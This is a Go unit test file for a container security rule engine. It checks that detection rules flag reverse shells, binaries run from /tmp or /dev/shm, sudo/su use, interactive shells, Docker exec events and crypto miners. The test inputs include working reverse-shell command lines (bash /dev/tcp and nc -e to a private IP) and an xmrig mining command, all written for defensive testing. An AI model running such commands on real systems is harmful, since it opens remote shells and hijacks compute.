package ruleengine_test

import (
	"testing"
	"time"

	"container-security-platform/backend/internal/models"
	"container-security-platform/backend/pkg/ruleengine"
)

// makeProcessEvent is a test helper that builds a synthetic Event with a
// ProcessEvent payload.
func makeProcessEvent(comm, cmdline, exePath string, uid int) *models.Event {
	return &models.Event{
		ID:          "test-evt-001",
		ContainerID: "testcontainer123",
		EventType:   models.EventTypeProcess,
		CreatedAt:   time.Now(),
		Payload: models.ProcessEvent{
			PID:         1234,
			PPID:        1,
			Comm:        comm,
			Cmdline:     cmdline,
			ExePath:     exePath,
			Username:    "root",
			UID:         uid,
			ContainerID: "testcontainer123",
		},
	}
}

func makeDockerEvent(action string) *models.Event {
	return &models.Event{
		ID:          "test-evt-002",
		ContainerID: "testcontainer123",
		EventType:   models.EventTypeDocker,
		CreatedAt:   time.Now(),
		Payload: models.DockerEventPayload{
			Action: action,
			Name:   "test-container",
			Image:  "ubuntu:22.04",
		},
	}
}

// ---------------------------------------------------------------------------
// Reverse Shell Rule
// ---------------------------------------------------------------------------

func TestReverseShellRule_BashDevTCP(t *testing.T) {
	rule := &ruleengine.ReverseShellRule{}
	evt := makeProcessEvent("bash", "bash -i >& /dev/tcp/192.168.1.50/4444 0>&1", "/bin/bash", 0)
	matched, err := rule.Evaluate(evt)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if !matched {
		t.Error("expected reverse shell to be detected for bash /dev/tcp/ pattern")
	}
}

func TestReverseShellRule_NcExec(t *testing.T) {
	rule := &ruleengine.ReverseShellRule{}
	evt := makeProcessEvent("nc", "nc -e /bin/sh 192.168.1.50 4444", "/usr/bin/nc", 0)
	matched, _ := rule.Evaluate(evt)
	if !matched {
		t.Error("expected nc -e pattern to be detected")
	}
}

func TestReverseShellRule_PythonSocket(t *testing.T) {
	rule := &ruleengine.ReverseShellRule{}
	evt := makeProcessEvent("python3", `python3 -c "import socket,os,pty"`, "/usr/bin/python3", 33)
	matched, _ := rule.Evaluate(evt)
	if !matched {
		t.Error("expected python socket reverse shell to be detected")
	}
}

func TestReverseShellRule_NoMatch(t *testing.T) {
	rule := &ruleengine.ReverseShellRule{}
	evt := makeProcessEvent("nginx", "nginx -g daemon off;", "/usr/sbin/nginx", 0)
	matched, _ := rule.Evaluate(evt)
	if matched {
		t.Error("expected nginx to NOT match reverse shell rule")
	}
}

// ---------------------------------------------------------------------------
// Suspicious Binary Rule
// ---------------------------------------------------------------------------

func TestSuspiciousBinaryRule_TmpExec(t *testing.T) {
	rule := &ruleengine.SuspiciousBinaryRule{}
	evt := makeProcessEvent("payload", "/tmp/payload --connect", "/tmp/payload", 1000)
	matched, _ := rule.Evaluate(evt)
	if !matched {
		t.Error("expected /tmp binary to be flagged as suspicious")
	}
}

func TestSuspiciousBinaryRule_DevShmExec(t *testing.T) {
	rule := &ruleengine.SuspiciousBinaryRule{}
	evt := makeProcessEvent("miner", "/dev/shm/miner", "/dev/shm/miner", 0)
	matched, _ := rule.Evaluate(evt)
	if !matched {
		t.Error("expected /dev/shm binary to be flagged as suspicious")
	}
}

func TestSuspiciousBinaryRule_NormalBinary(t *testing.T) {
	rule := &ruleengine.SuspiciousBinaryRule{}
	evt := makeProcessEvent("curl", "curl https://example.com", "/usr/bin/curl", 1000)
	matched, _ := rule.Evaluate(evt)
	if matched {
		t.Error("expected /usr/bin/curl to NOT match suspicious binary rule")
	}
}

// ---------------------------------------------------------------------------
// Privilege Escalation Rule
// ---------------------------------------------------------------------------

func TestPrivilegeEscalationRule_Sudo(t *testing.T) {
	rule := &ruleengine.PrivilegeEscalationRule{}
	evt := makeProcessEvent("sudo", "sudo -i", "/usr/bin/sudo", 1000)
	matched, _ := rule.Evaluate(evt)
	if !matched {
		t.Error("expected sudo to trigger privilege escalation rule")
	}
}

func TestPrivilegeEscalationRule_Su(t *testing.T) {
	rule := &ruleengine.PrivilegeEscalationRule{}
	evt := makeProcessEvent("su", "su -", "/bin/su", 1000)
	matched, _ := rule.Evaluate(evt)
	if !matched {
		t.Error("expected su to trigger privilege escalation rule")
	}
}

func TestPrivilegeEscalationRule_NormalProcess(t *testing.T) {
	rule := &ruleengine.PrivilegeEscalationRule{}
	evt := makeProcessEvent("node", "node server.js", "/usr/bin/node", 1000)
	matched, _ := rule.Evaluate(evt)
	if matched {
		t.Error("expected node to NOT match privilege escalation rule")
	}
}

// ---------------------------------------------------------------------------
// Shell Spawn Rule
// ---------------------------------------------------------------------------

func TestShellSpawnRule_BashInteractive(t *testing.T) {
	rule := &ruleengine.ShellSpawnRule{}
	evt := makeProcessEvent("bash", "bash -i", "/bin/bash", 0)
	matched, _ := rule.Evaluate(evt)
	if !matched {
		t.Error("expected bash -i to trigger shell spawn rule")
	}
}

// ---------------------------------------------------------------------------
// Dangerous Docker Event Rule
// ---------------------------------------------------------------------------

func TestDangerousDockerEventRule_ExecStart(t *testing.T) {
	rule := &ruleengine.DangerousDockerEventRule{}
	evt := makeDockerEvent("exec_start")
	matched, _ := rule.Evaluate(evt)
	if !matched {
		t.Error("expected exec_start to trigger dangerous Docker event rule")
	}
}

func TestDangerousDockerEventRule_NormalStart(t *testing.T) {
	rule := &ruleengine.DangerousDockerEventRule{}
	evt := makeDockerEvent("start")
	matched, _ := rule.Evaluate(evt)
	if matched {
		t.Error("expected 'start' to NOT match dangerous Docker event rule")
	}
}

// ---------------------------------------------------------------------------
// Crypto Miner Rule
// ---------------------------------------------------------------------------

func TestCryptoMinerRule_Xmrig(t *testing.T) {
	rule := &ruleengine.CryptoMinerRule{}
	evt := makeProcessEvent("xmrig", "xmrig -o stratum+tcp://pool.xmr.pt:3333", "/tmp/xmrig", 0)
	matched, _ := rule.Evaluate(evt)
	if !matched {
		t.Error("expected xmrig to trigger crypto miner rule")
	}
}

// ---------------------------------------------------------------------------
// Registry
// ---------------------------------------------------------------------------

func TestRegistryNoDuplicates(t *testing.T) {
	defer func() {
		if r := recover(); r == nil {
			t.Error("expected panic on duplicate rule registration")
		}
	}()
	reg := ruleengine.NewRegistry()
	reg.Register(&ruleengine.ReverseShellRule{})
	reg.Register(&ruleengine.ReverseShellRule{}) // should panic
}

func TestRegistryDefaultRules(t *testing.T) {
	reg := ruleengine.NewRegistry()
	ruleengine.RegisterDefaultRules(reg)
	if reg.Count() == 0 {
		t.Error("expected at least one rule to be registered")
	}
}
